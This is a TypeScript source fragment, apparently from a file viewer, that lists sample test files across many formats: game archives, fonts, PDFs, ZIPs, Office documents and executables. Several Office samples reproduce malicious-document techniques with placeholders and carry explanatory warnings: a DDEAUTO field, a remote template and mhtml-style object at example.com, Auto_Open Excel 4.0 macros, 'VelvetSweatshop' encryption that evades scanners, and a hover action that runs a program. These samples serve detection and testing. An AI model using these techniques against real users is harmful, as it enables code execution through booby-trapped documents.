        { name: 'generals.big', format: 'big', about: 'EA BIG archive, as Generals’ (BIGF): an INI and a string file, the tool’s “L231” mark', data: bigGenerals() },
        { name: 'redalert3.big', format: 'big', about: 'EA BIG archive, as Red Alert 3’s (BIG4): an INI packed with RefPack, files at multiples of 64', data: bigRedAlert3() },
        { name: 'refpack-packed.ini', format: 'refpack', about: 'An INI packed with RefPack (10 FB), under its own name, as Red Alert 3 keeps them', data: refPackedIni() },
        { name: 'ear-packed.ini', format: 'refpack', about: 'An INI packed with RefPack in Generals’ “EAR” wrapping, as Generals keeps its maps', data: earPackedIni() },
        { name: 'font-eob.fnt', format: 'fnt-eob', about: 'Westwood font v2 (Eye of the Beholder): 6 × 7, E, O and B drawn, the rest sharing a blank', data: eobFont() },
        { name: 'level1-eob.maz', format: 'maz-eob', about: 'Eye of the Beholder maze: a corridor, a door, stairs down and a lever', data: eobMaze() },
        { name: 'tiles-eob.vcn', format: 'vcn-eob', about: 'Eye of the Beholder wall tiles: bricks and a floor, unpacked', data: eobTiles() },
        { name: 'tiles-eob.vmp', format: 'vmp-eob', about: 'Eye of the Beholder view: one kind of wall, of bricks', data: eobView() },
        { name: 'brick-eob.dat', format: 'dec-eob', about: 'Eye of the Beholder decorations: a mirrored lever, then a plaque', data: eobDecorations() },
        { name: 'item.dat', format: 'items-eob', about: 'Eye of the Beholder ITEM.DAT: a sword, a potion and a key in a niche', data: eobItems() },
        { name: 'itemtype.dat', format: 'item-types-eob', about: 'Eye of the Beholder ITEMTYPE.DAT: an axe, a potion and a ring', data: eobItemTypes() },
        { name: 'level1-eob.inf', format: 'inf-eob', about: 'Eye of the Beholder level, unpacked: two monsters, a lever, a message, two cells that run the script', data: eobLevel() },
        { name: 'levels.tmp', format: 'levels-eob', about: 'Eye of the Beholder LEVELS.TMP: level 1 with its door opened, the rest not visited', data: eobLevels() },
        { name: 'eobdata.sav', format: 'save-eob', about: 'Eye of the Beholder saved game: two characters on level 1, its door opened', data: eobSave() },
        { name: 'strings-dune2000.uib', format: 'uib', about: 'Dune 2000 string table: a few texts, a map’s name, and a key used twice as the credits use theirs', data: d2kStringTable() },
        { name: 'layout-dune2000.uil', format: 'uil', about: 'Dune 2000 screen layout: a group box, and a text box naming a text in TEXT.UIB', data: d2kLayout() },
        { name: 'palette-jasc.pal', format: 'jasc-pal', about: 'JASC palette (Paint Shop Pro): the EGA colors, then a gray ramp', data: jascPalette() },
        { name: 'font.cff', format: 'cff', about: 'CFF font on its own, as a PDF embeds one (Type1C): two glyphs, .notdef and a square named A', data: cffFont() },
        { name: 'font.pfb', format: 'type1', about: 'Type 1 font in a PC’s segments (.pfb): seven glyphs, one with a flex, one that changes its hints, an accented one', data: type1Font() },
        { name: 'font.pfa', format: 'type1', about: 'The same Type 1 font with its encrypted part in hexadecimal (.pfa)', data: type1Font({ form: 'pfa' }) },
        { name: 'font.t1', format: 'type1', about: 'The same Type 1 font as it is, its encrypted part in binary (.t1)', data: type1Font({ form: 't1' }) },
        { name: 'font.afm', format: 'afm', about: 'The Type 1 font’s metrics (AFM): widths, bounds, two kerning pairs, a track, an accented letter', data: fontMetrics() },
        {
            name: 'table.csv',
            format: 'csv',
            about: 'Table separated by commas: headings, numbers, and values in quotes with a comma, a quote and a line break in them',
            data: Uint8Array.from(text('Name,Cost,Speed,Notes\r\nHarvester,1400,12,"Slow, but tough"\r\nQuad,400,40,"The ""scout"""\r\nCarryall,800,60,"Flies\r\non its own"\r\nMCV,900,8,\r\n')),
        },
        {
            name: 'table.tsv',
            format: 'csv',
            about: 'A table separated by tabs, as Excel writes “Unicode text”: UTF-16',
            data: Uint8Array.from([0xff, 0xfe, ...Array.from('Name\tCost\tSpeed\r\nHarvester\t1400\t12\r\nQuad\t400\t40\r\n').flatMap((c) => [c.charCodeAt(0), 0])]),
        },
        { name: 'font.pfm', format: 'pfm', about: 'The Type 1 font’s metrics as Windows has them (PFM): a width for each code, two kerning pairs, a track', data: windowsFontMetrics() },
        {
            name: 'document.md',
            format: 'markdown',
            about: 'Markdown document: headings, lists, a task list, a quote, a notice, code, a table, links, HTML, a footnote, a comment that doesn’t show',
            data: markdownDocument(),
        },
        {
            name: 'font.ttf',
            format: 'sfnt',
            about: 'TrueType font: a square, a curved diamond and a composite of the two; format 4 and 12 cmaps, post names, a kerning pair, a liga ligature',
            data: trueTypeFont(),
        },
        { name: 'font.otf', format: 'sfnt', about: 'OpenType font with CFF outlines: the CFF sample with head, hhea, maxp, OS/2, name, post, cmap and hmtx around it', data: openTypeCffFont() },
        {
            name: 'document.pdf',
            format: 'pdf',
            about: 'PDF 1.7: two pages of text in Helvetica, compressed; a bookmark for each, a link, a text file attached with its MD5; a cross-reference table',
            data: buildPdf(pdfSample(), { trailer: '/Root 1 0 R /Info 8 0 R' }),
        },
        {
            name: 'drawing.pdf',
            format: 'pdf',
            about: 'PDF 1.7 with pages to draw: shadings, a tiling pattern, see-through and multiplied shapes, a picture with a soft mask, a stencil, an embedded CFF font and a Type 3 one; a turned, cropped page with annotations and a hidden layer',
            data: buildPdf(pdfDrawingSample(), { trailer: '/Root 1 0 R /Info 8 0 R' }),
        },
        {
            name: 'document-objstm.pdf',
            format: 'pdf',
            about: 'PDF 1.5: the same two pages, most objects packed in an object stream, found through a cross-reference stream with a PNG predictor',
            data: buildPdf(plainDocument(), { version: '1.5', trailer: '/Root 1 0 R /Info 8 0 R', xrefStream: 10, objectStream: { num: 9, objects: [1, 2, 3, 5, 7, 8] } }),
        },
        {
            name: 'encrypted-rc4.pdf',
            format: 'pdf',
            about: 'PDF encrypted with RC4, 128-bit (revision 3), its user password empty and the owner’s “owner”: it opens without asking',
            data: buildPdf(plainDocument(), { version: '1.4', trailer: '/Root 1 0 R /Info 8 0 R', encrypt: 'rc4' }),
        },
        {
            name: 'encrypted-aes256.pdf',
            format: 'pdf',
            about: 'PDF encrypted with AES-256 (revision 6), its user password empty and the owner’s “owner”',
            data: buildPdf(plainDocument(), { trailer: '/Root 1 0 R /Info 8 0 R', encrypt: 'aes256' }),
        },
        {
            name: 'locked-aes128.pdf',
            format: 'pdf',
            about: 'PDF encrypted with AES-128 (revision 4), which asks for its password: “chimera” (the user’s) or “owner” (the owner’s)',
            data: buildPdf(plainDocument(), { version: '1.6', trailer: '/Root 1 0 R /Info 8 0 R', encrypt: 'aes128', password: new TextEncoder().encode('chimera') }),
        },
        {
            name: 'locked-aes256.pdf',
            format: 'pdf',
            about: 'PDF encrypted with AES-256 (revision 6), its catalog and pages in an encrypted object stream; it asks for its password: “chimera” (the user’s) or “owner” (the owner’s)',
            data: buildPdf(plainDocument(), {
                version: '2.0',
                trailer: '/Root 1 0 R /Info 8 0 R',
                xrefStream: 10,
                objectStream: { num: 9, objects: [1, 2, 3, 5, 7, 8] },
                encrypt: 'aes256',
                password: new TextEncoder().encode('chimera'),
            }),
        },
        {
            name: 'updated.pdf',
            format: 'pdf',
            about: 'PDF with an incremental update: the first page’s text changed, in a revision appended after the first',
            data: updatePdf(
                buildPdf(plainDocument(), { trailer: '/Root 1 0 R /Info 8 0 R' }),
                [{ num: 4, value: '<< /Filter /FlateDecode >>', stream: deflate(enc.encode('BT /F1 24 Tf 72 700 Td (Changed in an update.) Tj ET')) }],
                '/Root 1 0 R /Info 8 0 R'
            ),
        },
        { name: 'archive.zip', format: 'zip', about: 'ZIP archive: stored, Deflate and DCL-imploded files, a folder, a name in UTF-8, sizes in a descriptor, a comment', data: zipSample() },
        { name: 'archive-zip64.zip', format: 'zip', about: 'ZIP archive with ZIP64’s end record, locator, and header offsets in ZIP64 extra fields', data: zipSample({ zip64: true }) },
        {
            name: 'archive-extras.zip',
            format: 'zip',
            about: 'ZIP archive with extra fields: Unix times and owners, Windows times, a name in UTF-8, Android’s alignment; and a symbolic link',
            data: zipExtrasSample(),
        },
        {
            name: 'archive-locked.zip',
            format: 'zip',
            about: 'ZIP archive of files encrypted with a password, “chimera”: with PKWARE’s old cipher, and with WinZip’s AES, 128- and 256-bit',
            data: zipLockedSample(),
        },
        {
            name: 'document.docx',
            format: 'zip',
            about: 'Word document: styles, a two-level list, a table with merged cells, a picture, a link, a footnote, a header, a comment, a tracked change, hidden text',
            data: wordSample(),
        },
        {
            name: 'macros.docm',
            format: 'zip',
            about: 'Word document with macros, and a template, a DDE field and an object that reach outside it (to addresses that lead nowhere)',
            data: wordMacroSample(),
            warnings: [
                'It has macros: “Module1” holds code, which the program that opens it may run, if it’s allowed to. The source is shown under Preview, and under Contents as .bas and .cls files.',
            ],
            alerts: [
                'A field asks another program for data (“DDEAUTO c:\\\\example.exe ""”): Word starts the program it names when the document opens, after asking, and documents used it in 2017 to run commands.',
                'Its template is on another computer (http://example.com/template.dotm), and Word fetches it when the document opens: a way to bring in macros that aren’t in the file (template injection).',
                'An object in it is kept on another computer (http://example.com/page.html!), and Word fetches it when it’s shown or updated. An address like that, ending in “!” or starting with “mhtml:”, is how documents made Windows run a web page’s code (CVE-2021-40444, CVE-2022-30190).',
            ],
        },
        {
            name: 'workbook.xlsx',
            format: 'zip',
            about: 'Excel workbook: text, dates, money, a formula shared by three cells, one with no result saved, a name, a link, a comment, a picture, a hidden sheet and a hidden column',
            data: excelSample(),
        },
        {
            name: 'macros.xlsm',
            format: 'zip',
            about: 'Excel workbook with a hidden sheet of Excel 4.0 macros that shows a message on opening, and a formula that asks another program for data (one that doesn’t exist)',
            data: excelMacroSample(),
            warnings: [
                'It has Excel 4.0 macros, on “Macro1” (hidden): macros kept as a sheet of formulas, from before Visual Basic. Its name “Auto_Open” makes them run by themselves, if Excel is allowed to. Malware uses them because fewer security tools look at them.',
            ],
            alerts: ['Its formulas ask another program for data (DDE: “example|nothing”): Excel starts the program it names, after asking, and workbooks have used it to run commands.'],
        },
        {
            name: 'presentation.pptx',
            format: 'zip',
            about: 'PowerPoint presentation: text in lists, shapes and a group of them, a table, a picture cut round and turned, a link, a jump, notes, a comment, sections and a hidden slide',
            data: deckSample(),
        },
        {
            name: 'charts.pptx',
            format: 'zip',
            about: 'PowerPoint presentation with charts: columns with a line on an axis of its own, a pie, points with a trend, and a waterfall (Office 2016 on)',
            data: chartDeckSample(),
        },
        {
            name: 'binary.xlsb',
            format: 'zip',
            about: 'Excel binary workbook: the same orders as workbook.xlsx, kept as records rather than XML, with its formulas, a name, a link, a comment and a hidden sheet',
            data: excelBinarySample(),
        },
        {
            name: 'locked.docx',
            format: 'cfb',
            about: 'Word document encrypted with a password, “chimera”, the way Office 2010 and later do it (agile encryption)',
            data: compoundFile(encryptAgile(wordDocument({ body: '<w:p><w:r><w:t>You found the password.</w:t></w:r></w:p>' }), 'chimera', { spins: 10_000 })),
        },
        {
            name: 'locked.doc',
            format: 'cfb',
            about: 'Word 97 document encrypted with a password, “chimera”, the way Office 97 and 2000 do it (RC4 with a 40-bit key)',
            data: word97Document([], lockRc4('chimera')),
        },
        {
            name: 'locked.xls',
            format: 'cfb',
            about: 'Excel 97 workbook obfuscated with a password, “chimera”, the oldest way (XOR)',
            data: excelWorkbook({ lock: lockXor('chimera') }),
        },
        {
            name: 'locked.ppt',
            format: 'cfb',
            about: 'PowerPoint 97 presentation encrypted with a password, “chimera”, the way Office 2002 and 2003 do it (RC4 by the Windows CryptoAPI), its title and author too',
            data: presentation({ lock: lockCryptoApi('chimera', { properties: true }) }),
        },
        {
            name: 'velvet.xls',
            format: 'cfb',
            about: 'Excel 97 workbook encrypted with the password built into Excel, as Excel itself does when a workbook is protected against changes: it opens without asking',
            data: excelWorkbook({ lock: lockRc4('VelvetSweatshop') }),
            alerts: [
                'It’s encrypted with the password built into Excel, “VelvetSweatshop”: Excel opens it without asking for one, but a scanner that doesn’t try it sees only encrypted bytes. Malware is hidden this way. What’s inside is shown here, decrypted.',
            ],
        },
        {
            name: 'velvet.xlsx',
            format: 'cfb',
            about: 'Excel workbook encrypted with the password built into Excel, the way Office 2007 does it (standard encryption): it opens without asking',
            data: compoundFile(encryptStandard(excelSample(), 'VelvetSweatshop')),
            alerts: [
                'It’s encrypted with the password built into Excel, “VelvetSweatshop”: Excel opens it without asking for one, but a scanner that doesn’t try it sees only encrypted bytes. Malware is hidden this way. What’s inside is shown here, decrypted.',
            ],
        },
        { name: 'charts.xlsx', format: 'zip', about: 'Excel workbook with a chart that has no copy of its values, only the cells they’re in', data: chartBookSample() },
        {
            name: 'hover.ppsx',
            format: 'zip',
            about: 'PowerPoint show that starts a program (Notepad) when the mouse passes over its text',
            data: deckHoverSample(),
            alerts: ['Moving the mouse over something on slide 1 runs a program: “notepad.exe”. Nobody has to click: presentations have used this to run commands (the Zusy downloader did, in 2017).'],
        },
        { name: 'drawing.shg', format: 'shg', about: 'Windows Help picture: a metafile, with a hotspot that opens a popup', data: helpDrawing() },
        {
            name: 'help.hlp',
            format: 'winhelp',
            about: 'Windows Help file (Windows 3.1): two topics, one with a table in its non-scrolling band, two fonts, phrase-compressed and LZ77, indexes, a window, a picture with a hotspot',
            data: winHelp(),
        },
        {
            name: 'patch.rtp',
            format: 'rtpatch',
            about: 'RTPatch patch, laid out as Counterstrike’s: a file added, one deleted, and one changed by a program using every operation',
            data: rtPatch(),
        },
        {
            name: 'help-30.hlp',
            format: 'winhelp',
            about: 'Windows Help file (Windows 3.0): two topics, a popup and a jump by a topic’s number, a phrase table, a picture, nothing packed',
            data: winHelp30(),
        },
        { name: 'help-hall.hlp', format: 'winhelp', about: 'Windows Help file (Windows 95): the same, its phrases Hall-compressed', data: winHelp({ hall: true }) },
        { name: 'icons.icl', format: 'ne', about: 'Windows 3 icon library: a 16-bit module with no code, holding one 16 × 16 icon', data: iconLibrary() },
        { name: 'music.mid', format: 'midi', about: 'Standard MIDI file, two tracks: a tempo change halfway, a named melody written with running status', data: standardMidi() },
        { name: 'music.xmi', format: 'xmi', about: 'XMIDI music, two sequences: a phrase with an instrument from the bank, and a chord with a branch point', data: xmidiMusic() },
        { name: 'team.emc', format: 'emc', about: 'Dune II script for the computer’s teams, in the game’s own style: a subroutine, a loop, a call to it', data: emcScript() },
        { name: 'credits.eng', format: 'dune2-credits', about: 'Dune II credits, as 1.07’s: a title, a role and its names, a centered line, the small print', data: duneCredits() },
        { name: 'mentat.eng', format: 'mentat', about: 'Dune II mentat encyclopedia: a briefing topic and a structure, its text compressed as the game does', data: mentat() },
        { name: 'music.adl', format: 'adl', about: 'Westwood AdLib music, as Dune II’s: a conductor starting two voices, one looping as Westwood’s tools do', data: adlMusic() },
        {
            name: 'alfx.drv',
            format: 'westwood-drv',
            about: 'Westwood sound driver, laid out as Dune II’s ALFX.DRV: 18 functions, an AdLib player’s three music commands, every routine a bare return',
            data: westwoodDriver(),
        },
        { name: 'driver.adv', format: 'ail', about: 'Miles AIL 2 sound driver: the tables of a Sound Blaster digital driver, each function a bare RETF', data: ailDriver() },
        { name: 'signature.p7s', format: 'pkcs7', about: 'Authenticode signature (PKCS #7): a program’s hash, a code-signing certificate, the signer’s attributes', data: authenticode() },
        { name: 'certificate.cer', format: 'x509', about: 'Certificate (X.509 version 3) for code signing, with a 1,024-bit RSA key', data: Uint8Array.from(certificate()) },
        { name: 'program-le.exe', format: 'le', about: 'A Linear Executable (LE) as Watcom lays one out: two objects, an exported entry point, two fixups, an import', data: linearProgram() },
        { name: 'kernel.pbj', format: 'pbj', about: 'Pixel Bender kernel: reads a picture and multiplies its colors by a brightness', data: pixelBenderKernel() },
        { name: 'program-dos4gw.exe', format: 'mz', about: 'A 32-bit DOS program as DOS/4GW binds one: its loader, a DOS/16M module (VMM.EXP), then the program (LE) it runs', data: dos4gwProgram() },
        { name: 'program.exe', format: 'mz', about: 'DOS program linked as Borland’s TLINK does with overlays: relocations, the segment table, one overlay with a fixup', data: dosProgram() },
        {
            name: 'program-pe.exe',
            format: 'pe',
            about: 'Windows program (PE, 32-bit) that does nothing: an import, an export, debug info naming a PDB, an icon and version information',
            data: windowsProgram(),
        },
        { name: 'program-pe64.exe', format: 'pe', about: 'The same program, 64-bit (PE32+), with a Rich header as Microsoft’s linker leaves', data: windowsProgram({ wide: true, rich: true }) },
        {
            name: 'program-locknote.exe',
            format: 'pe',
            about: 'Windows program with a note kept in it as Steganos LockNote 2 keeps one, encrypted with a password, “chimera” (it isn’t LockNote, and does nothing)',
            data: windowsProgram({ payload: lockNote('You found the password.\r\nThis note is kept inside a program.\r\n', 'chimera') }),
        },
        { name: 'program-arm64.exe', format: 'pe', about: 'The same program for ARM64, with unwind information both packed and in full', data: windowsProgram({ wide: true, arm64: true }) },
        { name: 'resources.res', format: 'res', about: 'Resource file (.res) as a resource compiler writes one: an icon, a string, and a dialog that shows the icon', data: resourceFile() },
        {
            name: 'version-info.bin',
            format: 'version',
            about: 'Version information saved from a Windows program: version 1.0.0.0, five strings in English (US)',
            data: Uint8Array.from(versionResource()),
        },
        { name: 'program.pif', format: 'pif', about: 'Windows program information file: runs CHIMERA.EXE /SAMPLE, with a hot key, and settings for Windows 3 and 95', data: pif() },
        { name: 'strings-dune2.eng', format: 'strings', about: 'Dune II string table, compressed as the game does', data: stringTable(true) },
        { name: 'strings-dos.ger', format: 'strings', about: 'C&C-style string table, plain, with accented letters in DOS characters', data: stringTable(false) },
        { name: 'record.bin', format: 'recording-td', about: 'TD recorded game: a power plant built and placed, an infantryman sent across', data: tdRecording() },
        { name: 'map-td.bin', format: 'map-td', about: 'TD map terrain: clear around the edges, a road with a bend and a ford, rough ground, boulders', data: tdMap() },
        { name: 'movie.vqp', format: 'vqp', about: 'RA’s table for showing a movie at twice its width: the color between each two, from the same palette as sides.pal', data: blendTriangles() },
        { name: 'sides.pal', format: 'blend-table', about: 'TD palette blending table, made from the EGA colors and a gray ramp as the game makes them', data: blendTable() },
        { name: 'hmidrv.386', format: 'sos', about: 'HMI SOS sound driver library: two Sound Blaster drivers, for each DOS extender', data: sosLibrary() },
        { name: 'palette.pal', format: 'pal', about: 'VGA palette: the 16 EGA colors, then a gray ramp', data: palette6() },
        { name: 'dune.cfg', format: 'dune2-cfg', about: 'Dune II settings: MT-32 music, AdLib effects, Sound Blaster Pro voices, in German', data: duneCfg() },
        { name: 'options.cfg', format: 'dune2-options', about: 'Dune II game options, the game’s defaults', data: duneOptions() },
        { name: 'grayrmap.tbl', format: 'gray-remap', about: 'Dune II-style gray remap for palette.pal: each EGA color to the gray of its brightness', data: grayRemap() },
        { name: 'bmp-8.bmp', format: 'bmp', about: 'Windows bitmap: 256 colors, bottom row first, padded at the end as Paint pads them', data: bitmap(8, { pad: true }) },
        { name: 'bmp-4.bmp', format: 'bmp', about: 'Windows bitmap: 16 colors, two pixels a byte', data: bitmap(4) },
        { name: 'drawing.wmf', format: 'wmf', about: 'Windows metafile, placeable: shapes, a hatched roof, a bitmap and text on its side', data: wmfPicture() },
        { name: 'drawing.emf', format: 'emf', about: 'Enhanced metafile: a gradient, bars, a curve drawn as a path, spaced text and a comment', data: emfPicture() },
        { name: 'drawing-plus.emf', format: 'emf', about: 'Enhanced metafile drawn by EMF+ alone: see-through circles, a gradient, text in a box, and a WMF inside it', data: emfPlusPicture() },
        { name: 'bmp-24.bmp', format: 'bmp', about: 'Windows bitmap: 24-bit, top row first (a negative height)', data: bitmap(24) },
        { name: 'png-rgb.png', format: 'png', about: 'PNG picture: RGB, a color wheel of sorts', data: png(64, 64, (x, y) => [x * 4, y * 4, 255 - (x + y) * 2]) },
        {
            name: 'png-palette.png',
            format: 'png',
            about: 'PNG picture: the test card in 16 colors, 4-bit, interlaced, every row filter, with transparency, color chunks, a histogram, a date and text three ways',
            data: palettePng(),
        },
    ];
    const byName = (name: string) => out.find((s) => s.name === name)!.data;
    const archived: [string, Uint8Array][] = [
        ['CARD.CPS', byName('cps-none.cps')],
        ['TONE.VOC', byName('voc-pcm8.voc')],
        ['PALETTE.PAL', byName('palette.pal')],
    ];
    out.push(
        { name: 'pak-v1.pak', format: 'pak', about: 'Westwood PAK, version 1 (Eye of the Beholder), holding three of these', data: pak(1, archived) },
        { name: 'pak-v2.pak', format: 'pak', about: 'Westwood PAK, version 2 (Dune II), holding three of these', data: pak(2, archived) },
        { name: 'pak-v3.pak', format: 'pak', about: 'Westwood PAK, version 3 (Kyrandia 2 and 3), holding three of these', data: pak(3, archived) },
        {
            name: 'installshield.z',
            format: 'installshield-z',
            about: 'InstallShield 3 archive: two directories, two files imploded and one stored, three of these',
            data: installShieldZ([
                {
                    name: 'PICTURES',
                    files: [
                        { name: 'CARD.CPS', data: archived[0][1] },
                        { name: 'PALETTE.PAL', data: archived[2][1], stored: true },
                    ],
                },
                { name: 'SOUNDS', files: [{ name: 'TONE.VOC', data: archived[1][1] }] },
            ]),
        },
        {
            name: 'mp3-id3v24.mp3',
            format: 'mp3',
            about: 'MPEG-1 layer III: an ID3v2.4 tag with a footer, then two silent 417-byte frames at 128 kbit/s and 44,100 Hz',
            data: mp3Tagged(),
        },
        {
            name: 'picture.jp2',
            format: 'jpeg2000',
            about: 'JPEG 2000: 96 × 60 in sRGB, lossless (5/3 wavelet, color mixing), three sizes, 300 points per inch, and a note in XML',
            data: jpeg2000File(),
        },
        {
            name: 'picture.j2k',
            format: 'jpeg2000',
            about: 'JPEG 2000 codestream alone: 64 × 40, a gradient from black to white, lossless, two sizes',
            data: encodeCodestream(64, 40, [Array.from({ length: 64 * 40 }, (_, i) => Math.round((((i % 64) * 3 + Math.floor(i / 64) * 2) * 255) / 267))], 1, 'Made by hand for .chimera'),
        },
        {
            name: 'picture.jph',
            format: 'jpeg2000',
            about: 'High-throughput JPEG 2000 (HTJ2K): 64 × 48 in sRGB, lossless, three sizes',
            data: jp2(
                encodeCodestream(
                    64,
                    48,
                    [0, 1, 2].map((c) => Array.from({ length: 64 * 48 }, (_, i) => Math.round(127.5 + 127.5 * Math.cos(Math.hypot((i % 64) - 16 * (c + 1), Math.floor(i / 64) - 24) / 6)))),
                    2,
                    'Made by hand for .chimera',
                    {}
                ),
                64,
                48,
                3,
                16,
                [],
                'jph '
            ),
        },
        { name: 'page.jb2', format: 'jbig2', about: 'JBIG2: a page of 96 × 40, its letters from a dictionary of four symbols, and a drawing coded pixel by pixel', data: jbig2File() },
        {
            name: 'installshield.ins',
            format: 'installshield-ins',
            about: 'InstallShield 3 script: two system strings and two of its own, a number, a structure, a function of its own and one in a DLL, four bytes of code',
            data: installShieldScript(),
        },
        {
            name: 'installshield.ex_',
            format: 'installshield-engine',
            about: 'InstallShield 3 setup files: two of these, imploded, each with the second name setup unpacks it as',
            data: installShieldEngine([
                { name: 'CARD.CPS', alias: '_CARD.CPS', data: archived[0][1] },
                { name: 'TONE.VOC', alias: '_INV0432._MP', data: archived[1][1] },
            ]),
        },
        {
            name: 'installshield.pkg',
            format: 'installshield-pkg',
            about: 'InstallShield 3 package list: the files of installshield.z, in its two groups, at their unpacked sizes',
            data: installShieldPkg([
                {
                    name: 'INSTALLSHIELD.Z',
                    groups: [
                        {
                            name: 'PICTURES',
                            files: [
                                { name: 'CARD.CPS', size: archived[0][1].length },
                                { name: 'PALETTE.PAL', size: archived[2][1].length },
                            ],
                        },
                        { name: 'SOUNDS', files: [{ name: 'TONE.VOC', size: archived[1][1].length }] },
                    ],
                },
            ]),
        }
    );
    return out;
}
